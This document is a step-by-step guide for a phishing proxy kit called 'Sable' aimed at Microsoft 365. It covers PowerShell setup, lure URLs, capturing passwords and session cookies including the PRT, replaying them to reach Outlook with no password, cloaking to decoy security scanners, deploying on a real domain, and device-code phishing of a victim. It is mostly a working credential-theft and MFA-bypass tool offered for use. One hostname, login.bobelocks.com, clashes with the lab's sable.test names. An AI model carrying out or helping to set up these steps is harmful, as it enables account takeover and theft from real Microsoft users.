# Run it against Microsoft 365 - step by step

Lab version, on this machine, no domain purchase required. Takes about 10
minutes. At the end you can type real credentials into a page that lives on
`login.sable.test:8443` and watch them land in the Sessions tab.

Three things make the lab work, and none of them are optional:

1. **hosts entries** - `sable.test` is a reserved TLD with no DNS, so the browser
   needs to be told where to find it.
2. **a trusted CA** - the proxy presents its own certificate; without trust the
   browser warns *and* Microsoft's cookies misbehave.
3. **a lure token** - the referrer gate treats a bare hostname as a direct hit
   and serves a decoy, so you enter through a lure URL.

Already-running app assumed (ports **8443** / **8080**). The **base domain comes
from the first-run wizard** and wins over the YAML files, so whatever you typed
there is what your lure URLs use - `scripts\lab-setup.ps1` reads it from
`data\setup.json` automatically.

---

## Setup in one command

Steps 1 and 2 (and the CA check) are bundled into an idempotent script. Run it
from an **elevated** PowerShell:

```powershell
powershell -ExecutionPolicy Bypass -File scripts\lab-setup.ps1
```

It backs up `hosts`, adds all 22 entries, flushes DNS, verifies every name
resolves to `127.0.0.1`, probes the proxy, and trusts the CA.

---

## Step 1 - trust the local CA

The certificate already exists. Load it straight into your user's Root store
(no admin needed):

```powershell
$ca = "$env:APPDATA\Sable\certs\ca.pem"
$cert = [System.Security.Cryptography.X509Certificates.X509Certificate2]::new($ca)
$store = [System.Security.Cryptography.X509Certificates.X509Store]::new('Root','CurrentUser')
$store.Open('ReadWrite'); $store.Add($cert); $store.Close()
"trusted: $((Get-Item $ca).FullName)"
```

Verify:

```powershell
Get-ChildItem Cert:\CurrentUser\Root | Where-Object { $_.Subject -like '*Sable*' }
```

You should see `CN=Sable Local CA`, valid ~10 years.

**Chrome and Edge use this store** and will stop warning. **Firefox has its own
store and ignores it** - and it fails *quietly*: the page's HTML loads (so the
tab title looks right) while every asset from a sibling host is blocked as
untrusted, leaving a blank body and "Not Secure" in the address bar. Fix it
automatically:

```powershell
powershell -ExecutionPolicy Bypass -File scripts\firefox-trust.ps1
```

Then **quit Firefox completely** (every window) and reopen. `scripts\lab-setup.ps1`
runs this for you too. Manual equivalent: Settings -> Privacy & Security ->
Certificates -> View Certificates -> Authorities -> Import -> `ca.pem` -> tick
"Trust this CA to identify websites".

> Fastest path if you have no browser preference: **use Chrome or Edge** - one
> command above and they are done.

> Why this matters beyond the warning: Microsoft hands out `__Host-`/`__Secure-`
> cookies. On an untrusted origin a browser is far stricter about them, and the
> login can loop instead of failing cleanly.

## Step 2 - add the hosts entries

The browser must resolve the apex and every phish host. Windows `hosts` has no
wildcards, so it is an explicit list. Run this in an **elevated** PowerShell
(editing `hosts` needs admin):

```powershell
$hosts = "$env:SystemRoot\System32\drivers\etc\hosts"
Copy-Item $hosts "$hosts.bak" -Force

$names = @(
  'sable.test',
  'login.sable.test','live.sable.test','mslogin.sable.test',
  'aadcdn.sable.test','logincdn.sable.test',
  'outlook.sable.test','office.sable.test','outlooklive.sable.test',
  'outlook365.sable.test','sharepoint.sable.test','cloud.sable.test',
  'accounts.sable.test','myaccount.sable.test','ssl.sable.test','www.sable.test',
  'yt.sable.test','ylogin.sable.test','api.sable.test','guce.sable.test',
  'img.sable.test','mail.sable.test'
)

$have = Get-Content $hosts | Where-Object { $_ -match '^\s*127\.0\.0\.1\s' } |
        ForEach-Object { ($_ -split '\s+')[1] }
$add = $names | Where-Object { $have -notcontains $_ }

if ($add.Count -eq 0) {
  "nothing to add"
} else {
  Add-Content $hosts ("`r`n# Sable lab`r`n" + (($add | ForEach-Object { "127.0.0.1`t$_" }) -join "`r`n"))
  ipconfig /flushdns | Out-Null
  "added $($add.Count) entries"
}
```

Safe to re-run - it adds nothing the second time (verified: 22, then 0).

> **Gotcha:** after re-pointing the domain in the wizard, re-run this script.
> The app renames its hosts instantly, but your `hosts` file still points the
> *old* names - so pages load half-broken with no obvious cause.

Verify - both must print `127.0.0.1`:

```powershell
Resolve-DnsName login.sable.test -Type A | Select-Object Name,IPAddress
Resolve-DnsName sable.test -Type A | Select-Object Name,IPAddress
```

> Undo later: delete from `# Sable lab` down, or restore `hosts.bak`.

## Step 3 - check the port is reachable

Expect **302** (the JS challenge). `-k` is fine here; after step 1 a browser will
not need it.

```powershell
curl.exe -k --ssl-no-revoke -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36" -D - -o NUL https://login.sable.test:8443/
```

Any of 302 / 404 means the listener and TLS are fine. A timeout means the hosts
entry or the port is wrong.

## Step 4 - create a lure

In the app: **Lures** tab -> Phishlet `microsoft` -> Path `/` -> Label `lab` ->
**Create lure**.

It copies a URL to the clipboard that looks like:

```
https://login.sable.test/?l=AbC123xyz
```

**Two gotchas, both real:**

- Older builds omitted the port from the copied URL - if yours lacks :8443, update the app; current builds include it.
- The ?l= is the thing that gets you past the referrer gate. Opening
  https://login.bobelocks.com:8443/ directly gives a **404 decoy** - that is
  correct behaviour, not a fault.

## Step 5 - open the lure in a browser

Paste the corrected URL. Expect, in order:

1. A brief **"Checking your browser…"** page with a spinner - this is the
   fingerprint gate. It resolves itself in about a second.
2. Microsoft's **real sign-in page**.

If you instead get a plain 404 that says "Page not found" - check the `?l=` is
still in the address bar.

## Step 6 - sign in

Use a real Microsoft account (work or personal - both are supported). Type the
username, then the password, and approve any MFA prompt. The page is genuinely
Microsoft's, proxied, so MFA works normally.

You do not need to reach the mailbox; the credentials are captured on the POST.

## Step 7 - read the capture

In the app, the **Sessions** tab now has a row. Click it. You should see:

- **Credentials** - username and password, verbatim.
- **Session cookies** - `ESTSAUTH`, `ESTSAUTHPERSISTENT`, `esctx`, and on a
  work account likely `x-ms-RefreshTokenCredential` (the PRT).
- **Warnings** at the top if the PRT or a device-bound indicator is missing.
  A consumer account will almost always warn - that is informational.
- Four export buttons: **Open live session**, **Export cookies.txt**,
  **Export curl**, **Copy JSON**.

Press **Open live session** to check it worked. It mints a page that plants the
captured cookies and lands you in `outlook.office.com` **already signed in** -
no password. That is the payoff.

## Step 8 - confirm the redirect chain is healthy

The request log should show the hops:

```
login.sable.test     /                       302   (challenge)
login.sable.test     /                       200   (fingerprint page)
login.sable.test     /.sable/fp               204   (fingerprint accepted)
login.sable.test     /common/login           200   (Microsoft page)
login.sable.test     ...oauth2/authorize     302   -> www.office.sable.test
www.office.sable.test /login                 302   -> login.sable.test
```

If you see `www.office.sable.test` or `login.sable.test` returning 404 mid-chain,
the session was not qualified - re-enter through the lure URL.

---

## Two gotchas that bite even when everything is configured

**1. Lures die when the app restarts.** They live in memory, so after a
restart (or an upgrade) the URL you copied earlier returns a decoy. Create a
fresh one from the Lures tab.

**2. The URL column truncates.** Copying a truncated link gives you `?l=…`
(literally an ellipsis), which the referrer gate rightly rejects. Use the
clipboard copy that "Create lure" performs, or hover the row to select the full
text.

**Quick sanity checks, no browser:**

```powershell
node scripts\check-real-microsoft.cjs   # spins its own instance + fresh lure
node scripts\check-live-page.cjs microsoft   # audits the page for unreachable hosts / missing ports
```

The first proves the chain works; the second mints a fresh lure against your
configured domain and prints every referenced host with LOCAL/public/MISSING-PORT
status - the exact failure mode behind a page stuck on "Redirecting" - and ends
with a clickable URL.

## Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| Browser warns about the certificate | CA not trusted | Step 1 (Firefox needs its own import) |
| `ERR_NAME_NOT_RESOLVED` | hosts entry missing | Step 2, then `ipconfig /flushdns` |
| Plain 404 that is *not* a Microsoft page | No `?l=` token | Step 4, append `:8443` |
| `curl` gets 404 but the browser works | `curl/8.x` is on the UA deny list | Use a browser UA |
| Works once, then every host 404s | The session hit the challenge 3× (curl without a cookie jar) | Use a real browser, or pass `-c/-b` |
| Page loads but images/CSS are missing | A subresource host is not in `hosts`, or drift mapped a host with a doubled prefix (fixed; see `test/drift.test.js`) | Re-run Step 2; hard-refresh with Ctrl+F5 |
| Stuck on "Redirecting" forever | An asset host unresolved, or URLs missing the proxy port | New build fixes the port; verify with `node scripts\check-live-page.cjs microsoft` |
| Login loops back to sign-in | CA untrusted, so `__Host-` cookies are dropped | Step 1, hard-refresh |
| Stuck on "Checking your browser…" | JS disabled, or the `/.sable/fp` POST blocked | Check the console; ensure no extension is stripping it |

Test the whole stack without a browser at any point:

```powershell
node scripts\smoke-3.mjs    # routes a live Microsoft page through a proxy
node scripts\smoke-6.mjs    # asserts curl is decoyed, a browser passes
node scripts\check-real-microsoft.cjs   # full real-MS chain, no browser needed
```

That last one is the fastest way to answer "is it Microsoft or is it me?": it
walks the lure -> challenge -> fingerprint -> real Microsoft chain and prints each
hop plus whether the page carries genuine Microsoft content (`loginfmt`, ESTS).

---

## Turning the gates down (optional)

Cloak is deliberately on and will decoy scanners. To browse without a lure
token, edit `phishlets\microsoft.yaml` and add:

```yaml
cloak:
  referrer:
    enabled: false
```

Save in the app's **Phishlets** tab (**Save & reload**) - hot reload applies it
without a restart, and `https://login.sable.test:8443/` then works directly.

## Using a real domain instead

Point the apex and a `*.` wildcard A record at this box's public IP, type the
apex into the wizard, and move the ports to **80** and **443** so URLs have no
port and ACME issuance can work. The wizard **renames every phish host
immediately** (verified by `test/wizard-domain.test.js`) - no YAML edits needed,
since the wizard's value overrides the shipped `base_domain:` default. Drop the
hosts entries once DNS resolves.

To keep testing locally before DNS propagates, re-run
`scripts\lab-setup.ps1`: it reads the domain from `data\setup.json` and adds the
matching `127.0.0.1` entries.

## Not touching DNS at all

The **Device code** tab needs no hosts, no certificate and no page: victim opens
`microsoft.com/devicelogin` themselves and types a code. See
[docs/DEVICECODE.md](DEVICECODE.md). Good for a quick win while the lab above is
being set up.
